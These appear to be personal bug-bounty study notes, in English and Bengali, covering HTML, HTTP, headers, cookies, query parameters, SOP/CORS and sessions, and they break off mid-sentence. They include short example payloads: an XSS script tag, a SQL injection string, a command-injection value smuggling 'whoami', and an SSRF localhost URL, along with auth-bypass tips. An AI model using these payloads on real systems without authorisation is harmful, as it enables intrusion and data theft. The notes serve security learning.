# 1. Web Basics
HTML: Know how web pages are structured (tags, attributes, forms).
JavaScript: Understand how scripts run in the browser, especially DOM manipulation methods like innerHTML, document.write(), and eval(). Learn their behavior, risks, and best practices for safe usage.
# HTTP: Requests, Responses, Headers, Cookies, Query Parameters.
# HTML (HyperText Markup Language):
            HTML, which stands for HyperText Markup Language, is the standard markup language used to create and structure content on the World Wide Web. It provides the "skeleton" or basic structure of a webpage, using a system of tags to tell web browsers how to display text, images, links, and other multimedia. 
    Key Concepts
            ==> Hypertext: Refers to the links (hyperlinks) that connect web pages to one another, allowing users to navigate between different parts of a single website or different websites entirely.
            ==> Markup Language: This means HTML uses a series of annotations (tags) to define and organize elements within a document. It is not a programming language, as it lacks logical operations and conditions; instead, it provides structural instructions.
            ==> Elements and Tags: HTML is composed of elements, which are represented by tags. Most elements consist of an opening tag (e.g., <body>), content, and a closing tag (e.g., </body>).
            ==> Attributes: Attributes are used within the opening tag to provide additional information or properties for an element, such as the source file for an image (src) or the destination URL for a link (href). 
    How It Works
            HTML uses tags enclosed in angle brackets (e.g., <h1>, <p>) to create elements. Most elements consist of an opening tag, the content, and a closing tag: 
            <h1>My Heading</h1> — Defines a main heading.
            <p>This is a paragraph.</p> — Defines a block of text.
            <a href="url">Link</a> — Creates a clickable hyperlink. 
            
            HTML acts as the "skeleton" or blueprint of a webpage: 
            ==> Structure: It defines where headers, footers, and main content sections are located.
            ==> Display: Web browsers (like Chrome or Safari) read HTML files (ending in .html) and translate the code into the visual page you see.
            ==> Collaboration: It works alongside CSS (which handles the "skin" or styling) and JavaScript (which adds the "brain" or interactivity). 
    Common HTML Tags
            <html></html>: The root element that wraps all page content.
            <head></head>: Contains "behind-the-scenes" info like the page title and metadata.
            <body>: Contains all visible content like text and images.
            <h1> to <h6>: Used for headings of various sizes.
            <p>: Defines a paragraph of text.
            <a href="...">: Creates a link to another page.
            <img>: Embeds an image into the page. 
            <div>: The most versatile tag; it acts as a generic container used to group elements for layout and styling.
            <ul> & <li>: Used together to create unordered (bulleted) lists.
            <ol>: Used for ordered (numbered) lists.
     User Interaction (Forms)
            Forms are specialized sections used to collect data from users and send it to a server. 
            Container: The <form> tag wraps all interactive controls. Key attributes include action (the destination URL for data) and method (how data is sent, usually GET or POST). The main container for gathering user input.
            Input Controls:
            <input>: The primary tool for data entry, changed by its type attribute (e.g., type="text", password, or checkbox). A versatile field where users enter data, such as text, passwords, or checkboxes.
            <label>: Provides a clickable text caption for an input, improving accessibility on platforms like MDN.
            <button>: Triggers the form submission or other scripted actions. Creates a clickable button, often used to submit forms. 
            To see this in action, you can use the W3Schools HTML Tryit Editor to experiment with different tags and attributes in real-time.
    Semantic Tags (Modern Layouts)
            Modern web design uses "semantic" tags to tell search engines exactly what each part of the page does:
            <header>, <nav>, <main>, <footer>, and <section>
# User Input & Output
            "User input & output" refers to the communication between a computer system (program) and the outside world, which can be a human user or another system. 
            Input is the data or signals received by the system from the user or an external source. Output is the processed data or signals sent from the system back to the user or another destination. 
            Websites accept user data primarily through HTML <form> elements, using <input>, <textarea>, and <button> tags to gather information. Data is transmitted to a backend script defined in the form's action attribute via GET (in the URL) or POST (in the HTTP body) methods, facilitating actions like logins, search queries, and comment submissions. 

    Input handling: How websites accept user data (forms, comments, URLs).
            Websites handle user data through three main channels, each serving a distinct purpose for communication and interaction. 
            ==> 1. HTML Forms (Structured Input) : Forms are the primary way users submit substantial data like sign-up info, contact details, or orders. 
            The Container: All input fields are wrapped in a <form> tag.
            Method Types:
            GET: Appends data to the URL (e.g., search?q=query). Used for non-sensitive actions like searching.
            POST: Sends data hidden in the HTTP request body. Essential for sensitive data like passwords.
            Input Types: Developers use different <input> types (text, email, password, checkbox) to guide users and provide basic browser-level validation. 
            
            ==> 2. URL Parameters (Contextual Data) : URLs often carry data to tell the server exactly which content to display or how to filter it. 
            Structure: Data is added after a ? as key-value pairs (e.g., ?category=shoes&sort=price).
            Common Uses: Filtering & Sorting: Narrowing down products on e-commerce sites.
            Tracking: UTM parameters (like utm_source=email) help websites see where visitors came from.
            State Management: Passing a language preference or search term across different pages. 
            ==> 3. Comment Systems (User-Generated Content)
            Comments are a specialized form of input that requires high levels of moderation and dynamic updates. 
            Submission: Typically uses a <textarea> within a form, which sends the text to a database.
            AJAX/Real-time: Many modern sites use JavaScript (AJAX) to submit comments without refreshing the whole page, making the experience feel "live".
            ==> Processing: Because comments are public, servers must use sanitization (cleaning the text) and AI-powered moderation to block spam and offensive language before it is displayed to others. To ensure security, most modern platforms use tools like Google reCAPTCHA to prevent automated bots from abusing these input fields.

    Output rendering: How that data is displayed back to users. 
            ==> 1. Server-Side Rendering (SSR)
            In this traditional method, the server prepares the final webpage before sending it to your browser. 
            The Process: When you request a page (like a profile), the server pulls your data from a database and "injects" it into an HTML template.
            Result: Your browser receives a fully-formed HTML file that is ready to display immediately.
            Best for: SEO-sensitive sites (like blogs or news) and users on slower devices, as the server does the "heavy lifting". 
            ==> 2. Client-Side Rendering (CSR)
            Modern web apps often send a "blank" template first and let your browser build the page using JavaScript. 
            The Process: The server sends a minimal HTML "shell" and a JavaScript file. Once the script runs in your browser, it fetches data (usually in JSON format) and dynamically creates the HTML elements on your screen.
            Result: The initial load might show a loading spinner, but once loaded, the site feels fast and responsive without needing full page refreshes.
            Best for: Highly interactive platforms like social media (Facebook, Twitter) or dashboards. 
            ==> 3. The Browser's Internal "Critical Path" Regardless of how the HTML arrives, the browser engine (like Google Chrome's Blink) must follow these steps to put pixels on your screen. 
            ==> DOM Construction: Turns HTML code into a tree of "nodes".
            ==> CSSOM Construction: Processes CSS to understand how each node should look. Render Tree: Combines the DOM and CSSOM to decide exactly what is visible.
            ==> Layout (Reflow): Calculates the exact coordinates and size of every element.
            ==> Painting: Fills in pixels (colors, images, text) on the screen. For real-time feedback within a form, you can use the specialized HTML <output> tag combined with JavaScript to show calculations or status updates instantly. 
            
            "URL প্যারামিটার অনেক সময় SSR-এ সরাসরি HTML-এর ভেতরে ঢুকে যায় (Reflected) অথবা CSR-এ জাভাস্ক্রিপ্ট দিয়ে DOM-এ বসে (DOM-based)। তাই এটি হান্টিংয়ের জন্য সবথেকে সহজ ও কমন জায়গা।"
#    EXAMPLE  : SSR vs CSR (সহজ উদাহরণ দিয়ে)  
        []  ==> ১. SSR vs CSR (সহজ উদাহরণ দিয়ে)
            কল্পনা করো, তুমি একটা রেস্টুরেন্টে গিয়ে বার্গার অর্ডার করলে। এখন এই বার্গারটি তোমার কাছে দুইভাবে আসতে পারে:
            SSR (Server-Side Rendering) - "তৈরি করা খাবার"
            রেস্টুরেন্টের শেফ (Server) কিচেনের ভেতরেই বার্গারের রুটি, মাংস, সস সব সাজিয়ে একদম তৈরি করা বার্গার একটা প্লেটে করে তোমার সামনে নিয়ে আসলো। তুমি শুধু প্লেটটা ধরলে আর খাওয়া শুরু করলে।
            ওয়েবসাইটের ক্ষেত্রে: তুমি যখন কোনো পেজ রিকোয়েস্ট করো, সার্ভার নিজেই ডাটাবেস থেকে তথ্য নিয়ে HTML ফাইলটা পুরোপুরি তৈরি করে তোমার ব্রাউজারকে পাঠায়। ব্রাউজার শুধু সেটা দেখায়।
            হান্টিং টিপস: এখানে যদি শেফ (Server) সস দেওয়ার সময় ভুল করে বিষ (Malicious Script) মিশিয়ে দেয়, তবে সেটা সরাসরি তোমার পেজে চলে আসে। এটাকে আমরা সাধারণত Reflected XSS বলি।
            ==> CSR (Client-Side Rendering) - "নিজে বানিয়ে নেওয়া খাবার"
            রেস্টুরেন্ট তোমাকে একটা প্যাকেট দিল যাতে আলাদা আলাদা রুটি, মাংস আর সস আছে। সাথে একটা ইনস্ট্রাকশন পেপার (JavaScript) দিল যে কীভাবে সাজাতে হবে। এখন তুমি (Browser) নিজে ওই ইনস্ট্রাকশন দেখে বার্গারটা টেবিলের ওপর বসে বানালে।
            ওয়েবসাইটের ক্ষেত্রে: সার্ভার তোমাকে একটা ফাঁকা HTML ফাইল আর একটা জাভাস্ক্রিপ্ট ফাইল পাঠায়। তোমার ব্রাউজার ওই জাভাস্ক্রিপ্ট রান করে ডাটা টেনে এনে নিজের স্ক্রিনে পেজটা সাজিয়ে নেয়।
            হান্টিং টিপস: এখানে যদি ইনস্ট্রাকশন পেপারে লেখা থাকে "টেবিলের ওপর যা পাবে তাই বার্গারে ভরে দাও", আর আমি (Hacker) যদি টেবিলের ওপর একটা খারাপ জিনিস রেখে দেই, তবে তোমার ব্রাউজার ওটাকেই বার্গারের ভেতর ঢুকিয়ে নেবে। এটাকেই বলে DOM-based XSS। কারণ এখানে সার্ভার দোষ করেনি, ব্রাউজার নিজে পেজ বানানোর সময় ভুল ডাটা ঢুকিয়ে ফেলেছে।
        []  ==> ২. Critical Rendering Path (ব্রাউজার কীভাবে পেজ বানায়)
            ব্রাউজার যখন একটা কোড পায়, সে সাথে সাথে সেটা স্ক্রিনে দেখাতে পারে না। তাকে কয়েকটা ধাপ পার করতে হয়। এটাকে বলে Critical Rendering Path।
            ==> ধাপ ১: DOM (Document Object Model) তৈরি করা
            ব্রাউজার HTML কোড পড়ে পড়ে একটা গাছের মতো স্ট্রাকচার বানায়।
            মনে করো, তুমি একটা ঘর বানাচ্ছ। HTML হলো তোমার ইট-সিমেন্ট। ব্রাউজার প্রথমে ইটের পর ইট সাজিয়ে ঘরের কাঠামো বা দেয়াল তৈরি করে। এই দেয়ালটাই হলো DOM।
            হান্টার কেন এটা জানবে? কারণ তুমি যদি দেয়াল তৈরির সময় একটা 'বোমা' (যেমন: <script>alert(1)</script>) ইটের ফাঁকে ঢুকিয়ে দিতে পারো, তবে ব্রাউজার ওটাকেও দেয়ালের অংশ মনে করে গেঁথে ফেলবে। আর যখনই ওটা গেঁথে ফেলবে, বোমাটা ফেটে যাবে (অর্থাৎ স্ক্রিপ্ট রান করবে)।
            ==> ধাপ ২: CSSOM তৈরি করা
            ঘর তো বানালে, এখন দেয়ালে কী রঙ হবে, জানালা কত বড় হবে—এসব ঠিক করে CSS। ব্রাউজার সব CSS পড়ে একটা স্টাইল ম্যাপ তৈরি করে, যেটাকে বলে CSSOM।
            ==> ধাপ ৩: Render Tree (সবকিছু একসাথে করা)
            এখন ব্রাউজার দেখে কোন দেয়ালের রঙ কী হবে। যে দেয়ালটা আড়ালে আছে সেটাকে সে বাদ দেয়। এই ফাইনাল ম্যাপটাকে বলে Render Tree।
            ==> ধাপ ৪: Layout (জায়গা ঠিক করা)
            ব্রাউজার হিসাব করে দেখে স্ক্রিনের কোথায় কোন জিনিসটা বসবে (উপরে না নিচে, বামে না ডানে)।
            ==> ধাপ ৫: Painting (রঙ করা)
            সবশেষে ব্রাউজার স্ক্রিনে পিক্সেল বসিয়ে তোমাকে সুন্দর একটা ওয়েবসাইট দেখায়।
            কেন এটা তোমার জন্য গুরুত্বপূর্ণ?
            একজন হান্টার হিসেবে তোমাকে বুঝতে হবে:
            কোথায় ইনজেক্ট করবে? যদি ওয়েবসাইটটি CSR ব্যবহার করে (যেমন: React বা Vue দিয়ে বানানো), তবে তোমার লক্ষ্য হবে জাভাস্ক্রিপ্ট ফাইলগুলো দেখা। দেখা যে তারা সরাসরি URL থেকে ডাটা নিয়ে DOM-এ বসাচ্ছে কি না।
            কখন ইনজেক্ট করবে? ব্রাউজার যখন DOM তৈরি করে, তখনই হলো তোমার পেলোড পাঠানোর সেরা সময়। যদি তুমি এমন কিছু পাঠাও যা DOM তৈরির প্রসেসকে থামিয়ে দেয় বা বদলে দেয়, তবেই তুমি সাকসেসফুল।
        []  ==> এক কথায়:
            SSR মানে সার্ভার সব রান্না করে পাঠায়।
            CSR মানে ব্রাউজার নিজে রান্না করে।
            DOM হলো ব্রাউজারের বানানো সেই রান্নার রেসিপি বা কাঠামো।
# HTTP REQUESTs : 
            HTTP (Hypertext Transfer Protocol) is the foundation of data exchange on the web, operating through a structured request-response cycle between a client and a server. 
            EXAMPLE : Think of it as a formal letter you send to a company. The letter has a specific format so the company knows exactly what you want and who you are.
   
    # The Anatomy of an HTTP Request : 
        1. The Request Line (The "What") [Method, Target (Path),Version]
                This is the very first line of the message. It tells the server:
                ==> Method: What action to take (e.g., GET to view a page, POST to submit a form).
                ==> Target (Path): Which specific page or file you want (e.g., /admin/settings).
                ==> Version: The protocol being used (usually HTTP/1.1 or HTTP/2).
        2. Request Headers (The "Who & How")
                ==> Host: The domain name of the server (e.g., target.com).
                ==> Cookie: Your identity/session token. If a hunter steals this, they can take over your account.
                ==> Authorization: Used for API keys or login credentials.
                ==> User-Agent: Information about your browser and OS.
        3. Request Body (The "Data")
                This is the actual content you are sending to the server. It is usually used with POST or PUT methods.
                Examples: Your username/password during login, or a comment you post on a blog.
                Hunter's Focus: This is where you inject payloads for SQL Injection, XSS, or Command Injection.
# HTTP RESPONSE : 
            HTTP Response is the message a server sends back to a client (like your browser) after receiving and processing an HTTP request. To a bug hunter, the response is a goldmine of information about the server’s technology stack, its internal logic, and potential security misconfigurations. 
        1. Structure of an HTTP Response
            ==> Status Line: The first line of the response. It includes the HTTP version (e.g., HTTP/1.1), a three-digit status code, and a human-readable reason phrase (e.g., 200 OK).
            ==> Response Headers: Metadata in key-value pairs that describe the server's environment or the nature of the content being sent back.
            ==> Response Body: The optional payload containing requested data (HTML, JSON, images) or error details.
        2. Status Codes: The Hunter's Indicators 
            ==> 1xx	Informational, 2xx	Success, 3xx Redirection, 4xx Client Error , 5xx Server Error . 
        3. Critical Security Headers to Analyze
            ==> Set-Cookie: Look for the HttpOnly and Secure flags, SameSite (Strict/Lax/None) If missing, session hijacking via XSS is possible.
            ==> Content-Security-Policy (CSP): A missing or poorly configured CSP is a primary gateway for Cross-Site Scripting (XSS).
            ==> X-Frame-Options: If this is missing, the site can be embedded in an iframe, making it vulnerable to Clickjacking.
            ==> Server / X-Powered-By: These often leak the server version or framework (e.g., Server: Apache/2.4.41), which helps in finding known CVEs for that specific software. 
# HTTP headers : 
            HTTP headers are additional information or metadata exchanged between a client (like your browser) and a server. They are located at the beginning of every request and response, acting as instructions that tell the server how to process data or tell the browser how to display content.
            EXAMPLE : metadate = KEY : Value  [Content-Type: application/json]
        Type Of Headers : 
            1. Request Headers (Client → Server)  [Host,User-Agent,Referer, Accept ]
            2. Response Headers (Server → Client) [Set-Cookie,Location ]
            3. Security Headers (The Shield) [Content-Security-Policy (CSP), X-Frame-Options, Strict-Transport-Security (HSTS), X-Content-Type-Options: nosniff ]
            4. Entity/Representation Headers [Content-Type, Content-Length, ]
            5. Custom/Experimental Headers [X-Forwarded-For,X-Admin-True ]
            6. CORS (Cross-Origin Resource Sharing) Headers:
            রেসপন্স হেডারের ক্ষেত্রে Access-Control-Allow-Origin হেডারটি মিসিং আছে। বাগ হান্টিংয়ে CORS মিসকনফিগারেশন একটি বড় ভলনারেবিলিটি।
            7. Referer Header-এর ঝুঁকি:
            রিকোয়েস্ট হেডারে Referer নিয়ে ছোট করে লিখতে পারো যে, এতে অনেক সময় সেনসিটিভ টোকেন বা ইউআরএল লিক হয় (Information Disclosure)।
#   * HTTP Methods :
            GET: Used to retrieve data.
            POST: Used to send data (login, file uploads). 
            PUT: Used to upload or replace a file.
            DELETE: Used to remove a resource.
            OPTIONS: Asks the server which methods are supported.
            TRACE: Echoes back the request. to see debug mode
            HEAD : HEAD method is identical to GET but returns no response body. If a server tracks "rate-limiting" based on body size, you might bypass it using HEAD.
            Patch :  Change past of resource . 
#   * HTTP Status Codes  : 
            1. 2xx Success  [200 OK: The request worked. 201 Created: Often seen after a successful POST or PUT.]
            2. 3xx Redirection [301 Moved Permanently / 302 Found: The server is sending you elsewhere.]
            3. 4xx Client Error [ [] 401 Unauthorized: You need to log in. Try to bypass this using Header Manipulation (e.g., X-Custom-IP-Authorization). [] 403 Forbidden: The server understood the request but refuses to fulfill it. [] 404 Not Found: Use tools like ffuf to "fuzz" for hidden directories. A 404 on /admin but a 403 on /backup tells you the backup folder exists! [] 405 Method Not Allowed: The server tells you which methods are blocked. If POST is blocked, try PUT or PATCH.
            4. 5xx Server Error : A 5xx error often means you have "broken" the server's logic—this is the first step to a Critical bug. [500 Internal Server Error, 502 Bad Gateway / 504 Gateway Timeout ]]
            # Bug Hunter's Cheat Sheet:
            Code	Interpretation	Potential Bug
            403	Access Denied	Path Traversal / Broken Access Control
            404	Page Missing	Information Disclosure (via Fuzzing)
            500	Server Crash	SQLi, File Inclusion, or Logic Bug
            302	Redirect	Open Redirection / SSRF
# Cookies :
            Cookies are small text files, also known as HTTP cookies, that websites store on a user's browser to "remember" information. They allow websites to recognize devices, track user activity, and maintain stateful information (like shopping cart items or login status) between visits. They typically contain the site name, duration, and a unique ID.They act as a "memory" for websites, 
    Key Functions of Cookies :
            ==> Session Management: Recognizing users, keeping them logged in, and tracking items in a shopping cart.
            ==> Personalization: Customizing advertising, language preferences, or themes based on browsing history.
            ==> Tracking and Analytics: Monitoring how users interact with a site, which pages they visit, and how long they stay.
    Types of Cookies : 
            ==> Session Cookies: Temporary files deleted immediately when the browser is closed.
            ==> Persistent Cookies: Stored on the device for a set period, used to remember preferences for future visits.
            ==> First-Party Cookies: Set by the website directly being visited.
            ==> Third-Party Cookies: Set by external websites, often for marketing and tracking across multiple sites. 
# Query Parameters: 
            Query parameters are a defined set of parameters (key-value pair) attached to the end of a URL used to provide additional information to a web server when making requests. They are an important part of the URL that define specific content or actions based on the data being passed.
            
            To append query params to the end of a URL, a question mark (?) is added followed immediately by a query parameter. To add multiple parameters, an ampersand (&) is added in between each, joining them to form a query string parameter. These can be created by any variation of object types or lengths such as strings, arrays, and numbers. The following is an example:
            In the URL below, the query parameters are category=shoes and color=red:
            https://example.com/shop?category=shoes&color=red

    Structure of a URL with Query Parameters
           ==> Question Mark (?): Separates the base URL (and path) from the query parameters.
            ==> Key-Value Pairs: Data is passed as key=value. For example, in q=shoes, q is the key and shoes is the value.
            ==> Ampersand (&): Used to separate multiple parameters within the same URL. 
            Example: https://example.com/search?category=shoes&color=black&page=2
            category=shoes
            color=black
            page=2
    Key Technical Characteristics
            ==> Optionality: Unlike path parameters, query parameters are usually optional. The same route can often handle requests with or without them.
            ==> Type Persistence: Values in a URL are naturally strings. Developers often need to manually convert them to other types (like integers for page numbers) on the server side.
            ==> Encoding: Special characters (like spaces) must be URL-encoded (e.g., a space becomes %20) to ensure the URL remains valid.
            ==> State Management: They provide a way to maintain state in a stateless HTTP protocol environment by storing temporary data directly in the URL.
    Key Vulnerability Classes 
            ==> IDOR  : ?user_id=123 to ?user_id=124 to access another user's private data.
            ==> SQL Injection (SQLi): ?id=1' OR 1=1--) to bypass authentication or dump databases.
            ==> Cross-Site Scripting (XSS):  (e.g., ?search=<script>alert(1)</script>) that execute in other users' browsers if the value is reflected in the page.
            ==> Command Injection: Using shell metacharacters (e.g., ?file=test.txt;whoami) to execute OS commands.
            ==> SSRF (Server-Side Request Forgery): Forcing a server to make requests to internal or external URLs by manipulating parameters like ?url=http://127.0.0.1.
            ==> Parameter Pollution (HPP): Sending multiple parameters with the same name (e.g., ?id=1&id=2) to confuse the backend and bypass security filters.
            
    Use the OWASP Top 25 Parameters list to prioritize which parameters to fuzz first based on their historical vulnerability frequency.  https://owasp.org/www-project-top-25-parameters/
=====================================
# 2. Browser Security Concepts 
# Same-Origin Policy (SOP): Prevents scripts from one site accessing data from another.
    shamim vai note  [NAME  : ]
    # [SOP-&-CROS] Same-Origin Policy and CORS

    - Origins and the Same-Origin Policy (SOP)
    - Cross-Origin Resource Sharing (CORS)
    - Sending Requests Between Origins


    Modern web applications often use resources and data from multiple domains or web sites. Web applications load images, fonts, and even JavaScript from external domains. When an HTML page or other resource on one domain instructs a browser to load content from another domain, the resulting request is a cross-origin request


    Browsers implement the Same-Origin Policy (SOP), a protective mechanism that limits how JavaScript code can interact with such requests and their responses. Developers can use Cross-Origin Resource Sharing (CORS) to selectively relax the SOP on their applications.

# Origins and the Same-Origin Policy (SOP)

    - Understand what an origin is in the context of web applications
    - Understand the Same-Origin Policy


    In the context of web applications, an origin is a subset of a URL. It is the combination of a protocol, a hostname, & a port number

    Let's review a sample URL and determine its origin :

        - URL: https://www.exemple.com/blog/
        - Origin:  https://www.exemple.com


    [ Explain :: Our sample URL's protocol is HTTPS. Its domain is www.example.com. The URL does not include an clear port number, so its origin uses the default port number of HTTPS [443]. Notice that the origin includes the entire domain name, including the "www" subdomain, but does not include the path value (/blog).]


    We can also use JavaScript to derive the origin of a URL:

    steps :

        - Open your web browser and then open its JavaScript Console
        - Declare a new URL object by typing u = new URL("https://www.example.com/blog")
        - Check the URL's origin by typing u.origin

        - We can also read the origin property on the global scope after loading a web page

            - self.origin
            - window.origin


    Now that we understand origins, let's review the Same-origin Policy (SOP)

    The SOP is a protective mechanism that web browsers implement to prevents resources loaded on one origin from accessing resources loaded from a different origin. A resource can be an image, HTML, data, JSON, etc

    Without the SOP, the web would be a much more dangerous place, allowing any website we visit to read our emails, check our bank balances, and view other information from our logged-in sessions

    Instead, SOP allows cross-origin requests, but blocks JavaScript from accessing the results of the request. This might seem confusing since plenty of websites have images, scripts, and other resources loaded from third-party origins.

    Let's consider an example in which https://example.com/blog uses JavaScript to access multiple resources. Some resources might be on the same domain, but on a different page. Others might be on a completely different domain

    Let's consider how same-origin policy work here:

        - https://examole.com/myInfo	Allowed	 Same Origin
        - http://examole.com/users.json	Blocked	 Different Scheme and Port
        - https://api.examole.com/info	Blocked	 Different Domain
        - https://examole.com:8443/files Blocked Different Port
        - https://bar.com/analytics.js	Blocked	 Different Domain


    All of the requests would be sent, but the JavaScript on https://example.com/blog would not be able to read the response of those marked as "Blocked"


    How do web pages embed images or other content from different domains?

    SOP enforcement depends on the type of cross-origin request, which can be divided into embeds, writes, and reads

    Use of content delivery networks (CDN), embeds might be the most common type of cross-origin interaction. Many web applications embed JavaScript files, images, fonts, and videos from CDNs or other external domains.

    It is important to note that embedding JavaScript in this way effectively bypasses the SOP. In other words, the embedded JavaScript code would be able to read the contents of the embedding page

    For example if we were to visit the https://human.com/blog directly, it could not access the contents of https://example.com/blog. However, if https://example.com/blog loads the contents of https://human.com/blog with a <script> tag, the JavaScript code would have access to the page contents

    Cross-origin writes are links, redirects, and form submissions. We can think of writes as one-way traffic. One origin can initiate a write to a different origin, but it cannot access the response

    For example, https://example.com/blog can have a form that sends a POST request to https://human.com, but SOP will block JavaScript on https://example.com/blog from accessing the response. Accessing the response would constitute a read interaction, which are all typically blocked by SOP

    While this Learning focuses on SOP and CORS, it is worth mentioning cross-site request forgery (CSRF) attacks, which exploit SOP allowing cross-origin writes. Attackers use CSRF attacks to perform actions as the victim user.

    For example, an attacker might embed a hidden form in a page that automatically submits to perform some action, such as changing a password, creating a new user, or otherwise manipulating the user's account and application access

    CSRF vulnerabilities have become less common in recent years since many frameworks include CSRF protections. Web applications can also set the SameSite attribute on cookies to indicate how browsers should handle the cookies on cross-origin requests. If a cookie has the SameSite attribute set to Lax, browsers will not send the cookie on cross-origin requests

    CSRF attacks usually require victims to have an active, authenticated session on the target site. If the browser doesn't send session cookies on the CSRF request, the attack will typically fail. Most browsers will default cookies to SameSite=Lax if no other SameSite value is set.

    Web applications can use Cross-origin Resource Sharing to enable cross-domain reads

# Cookies & Sessions: How authentication tokens are stored and used:  [https://tsharma2907.medium.com/]
            In web applications, maintaining user authentication and session management is a critical aspect of ensuring a secure and smooth user experience. Two common methods for handling user sessions are session tokens and session cookies. Although both serve the purpose of maintaining a user’s session state, they work in distinct ways, each with its own advantages and disadvantages. This article delves into the key differences between session tokens and session cookies, exploring how they function, their use cases, and how to choose between them for web development projects.
    Understanding Sessions in Web Applications
            When a user logs into a web application, the system needs to remember who the user is for the duration of their interaction. Since HTTP is a stateless protocol, the server doesn’t inherently retain any memory of users between requests. To overcome this, session management mechanisms, such as session tokens and session cookies, are employed.
    What Are Session Tokens?
            Session tokens are unique identifiers issued by the server after a user successfully logs in. These tokens are often randomly generated and act as a key for retrieving user session data stored on the server or within a database. Once issued, the token is sent to the client (browser or mobile app) and is included in each subsequent request to identify the user.
    Characteristics of Session Tokens:
            ==> Stateless Authentication: Session tokens enable stateless authentication. They don’t store user data directly but rather act as a reference to the user’s session state stored on the server.
            ==> Bearer Tokens: Most session tokens are treated as “bearer tokens,” meaning that possessing the token provides access. Therefore, securing the token during transmission and storage is crucial.
            Token Format: Session tokens can be in various formats, such as JSON Web Tokens (JWTs), opaque tokens, or custom strings.
    How Session Tokens Work:
            ==> User Login: When a user logs in, the server verifies the credentials and generates a session token.
            Token Storage: The token is sent to the client and stored locally, typically in the browser’s localStorage or sessionStorage for web applications or in a secure location for mobile apps.
            Subsequent Requests: For each subsequent request, the client includes the session token in the HTTP headers, such as the Authorization header.
            ==> Token Validation: The server verifies the token with every request to authenticate the user.
    What Are Session Cookies?
            Session cookies are small data files stored on the client’s device by the browser. They are sent by the server during user authentication and automatically included in subsequent HTTP requests, allowing the server to identify the user’s session.
    Characteristics of Session Cookies:
            ==> Stateful Authentication: Session cookies rely on the server maintaining session state. When a user logs in, session data is stored on the server, and the cookie acts as a reference to this data.
            Storage: Cookies are stored in the browser and are automatically managed by the browser itself. This means they don’t require manual handling, unlike session tokens.
            ==> Expiration: Cookies can have expiration dates, allowing them to persist across browser sessions or be deleted once the browser is closed.
            How Session Cookies Work:
            ==> User Login: When a user logs in, the server creates a session and stores relevant data. It sends a session cookie back to the client.
            ==> Cookie Storage: The client stores the session cookie, and it is automatically included in subsequent HTTP requests to the server.
            Session Identification: The server reads the cookie and maps it to the session data stored on the server, identifying the user.
    Advantages and Disadvantages of Session Tokens
        Advantages:
            Flexibility: Session tokens are ideal for Single Page Applications (SPAs) and mobile apps, as they offer more control over how they are managed and transmitted.
            Statelessness: Since session tokens don’t rely on server-side storage, they can be more scalable for large applications.
            Cross-Origin Support: They can be used across different domains without facing the limitations imposed by cookie policies.
        Disadvantages:
            XSS Vulnerability: If stored in localStorage or sessionStorage, tokens are susceptible to Cross-Site Scripting (XSS) attacks.
            Manual Handling: Developers need to implement mechanisms to handle token storage, retrieval, and inclusion in HTTP requests.
    Advantages and Disadvantages of Session Cookies
        Advantages:
            Automatic Management: Browsers handle session cookie storage and transmission, reducing the burden on developers.
            Security Features: Cookies can be made secure with attributes such as HttpOnly (prevents JavaScript access), Secure (transmits only over HTTPS), and SameSite (mitigates CSRF attacks).
            Compatibility: Well-suited for traditional web applications that rely on browser-server interactions.
        Disadvantages:
            Vulnerable to CSRF: Session cookies are susceptible to Cross-Site Request Forgery (CSRF) attacks.
            Limited to Browser Use: Cookies are limited to browser-based applications, making them less suitable for mobile apps or certain API interactions.
    Security Concerns and Best Practices
        Session Tokens:
            Prevent XSS: Ensure proper input sanitization and use Content Security Policy (CSP) headers to mitigate XSS risks.
            Secure Storage: Avoid storing session tokens in localStorage or sessionStorage if possible. Consider using secure HTTP-only cookies for token storage.
            Short Expiration: Use short-lived tokens and refresh them periodically to reduce the impact of token theft.
        Session Cookies:
            Use Secure Attributes: Always set the HttpOnly, Secure, and SameSite attributes on cookies to enhance security.
            Mitigate CSRF: Implement anti-CSRF tokens to protect against forgery attacks.
            Proper Expiration: Set appropriate expiration times for cookies based on the session duration.
    Use Cases: When to Choose Session Tokens vs. Session Cookies
        Session Tokens Are Ideal For:
            Mobile Applications: Since mobile apps often interact with APIs, using session tokens provides flexibility in managing sessions.
            Single Page Applications (SPAs): SPAs often interact with back-end APIs, making session tokens more suitable due to their stateless nature.
            Microservices Architecture: Tokens work well with distributed systems, allowing multiple services to authenticate requests.
            Session Cookies Are Ideal For:
            Traditional Web Applications: Session cookies are perfect for applications with server-rendered pages and typical browser interactions.
            Browser-Based Sessions: If the application solely relies on browser-based sessions, cookies provide a more straightforward approach.
    Conclusion
            Session tokens and session cookies are essential tools for managing user sessions in web applications. While session cookies offer a simple, browser-managed solution for stateful authentication, session tokens provide greater flexibility, scalability, and compatibility with modern application architectures. The choice between the two depends on your application’s requirements, security considerations, and the platforms you intend to support.
# Session : 
            A web session is a mechanism used by web applications to maintain a continuous, "stateful" interaction with a specific user over the inherently stateless HTTP protocol. It represents a series of actions a user takes on a website within a defined period of time, such as navigating between pages, logging in, or adding items to a shopping cart. 

            A session is a specific, dedicated period of time used for a particular activity, meeting, or purpose. It frequently refers to a formal meeting of a court, parliament, or committee ("in session"), as well as scheduled academic terms, therapy appointments, or training workouts. 
    How Web Sessions Work
            When a user visits a website that uses sessions, the process generally follows these steps: 
            ==> Initiation: When a user first interacts with the website (e.g., visits a page or logs in), the server generates a unique session ID.
            ==> ID Exchange: This unique session ID is sent back to the user's browser, typically stored in a small text file called a cookie.
            ==> Server-Side Storage: The actual session data (e.g., login status, user ID, shopping cart contents, preferences) is stored securely on the server (in memory, a database, or files) and linked to that specific session ID.
            ==> Subsequent Requests: For every subsequent request, the user's browser automatically sends the session ID cookie back to the server.
            ==> Data Retrieval: The server uses the ID to retrieve the associated session data, allowing the application to "remember" the user and maintain their state across different pages and requests.
    Key Characteristics and Use Cases
            ==> Statefulness: Sessions overcome the stateless nature of HTTP, allowing a seamless user experience (e.g., staying logged in while browsing).
            ==> Security: Since sensitive user data is stored on the server and only a random ID is exchanged, sessions are more secure for handling information like credentials or financial data compared to storing everything in client-side cookies.
            ==> Temporary: Sessions have an expiration time. They usually end when the user closes their browser or after a set period of inactivity (commonly 30 minutes), after which a new session would be started upon the user's return.
            Use Cases: Sessions are essential for:
                    Maintaining user authentication (login status).
                    Tracking items in an e-commerce shopping cart.
                    Storing temporary form data across multiple pages.
                    Personalizing user experience and preferences.  
    কল্পনা করো, তুমি একটা জনপ্রিয় কাচ্চি বিরিয়ানির দোকানে খেতে গিয়েছ।
